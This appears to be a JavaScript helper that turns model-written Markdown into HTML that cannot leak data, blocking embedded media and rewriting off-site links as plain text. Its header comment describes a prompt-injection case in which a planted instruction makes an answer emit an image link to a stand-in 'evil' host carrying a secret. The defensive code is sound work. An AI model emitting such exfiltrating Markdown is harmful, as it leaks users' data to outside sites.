// Markdown from the model (answers) and generated wiki pages, turned into HTML that can't leak data (change 0018).
// An answer can be steered by a planted instruction in a document; Markdown like ![x](https://evil/?d=secret)
// would make the browser send text to another site without a click. So: no images or other embedded content,
// and links to other sites become plain text that shows where they point. Needs marked and DOMPurify first.
(function () {
  const FORBID_TAGS = ["img", "picture", "source", "video", "audio", "track", "iframe", "frame", "embed", "object",
    "svg", "math", "form", "input", "button", "textarea", "select", "style", "link", "meta", "base"];
  const FORBID_ATTR = ["style", "srcset", "ping", "background", "poster", "formaction", "action"];

  function safeMarkdown(md, options) {
    const html = DOMPurify.sanitize(marked.parse(md || "", options || {}),
      { FORBID_TAGS, FORBID_ATTR, ALLOW_DATA_ATTR: false });
    const t = document.createElement("template");
    t.innerHTML = html;
    t.content.querySelectorAll("a").forEach((a) => {
      let url = null;
      try { url = new URL(a.getAttribute("href") || "", window.location.href); } catch (e) { url = null; }
      if (url && url.origin === window.location.origin && /^https?:$/.test(url.protocol)) {
        a.rel = "noopener";
        return;
      }
      const span = document.createElement("span");
      span.className = "ext-link";
      span.textContent = a.textContent + (url && /^https?:$/.test(url.protocol) ? " (" + url.hostname + ")" : "");
      span.title = "Links to other sites aren't followed from answers. Copy the address if you trust it.";
      a.replaceWith(span);
    });
    return t.innerHTML;
  }

  window.safeMarkdown = safeMarkdown;
})();
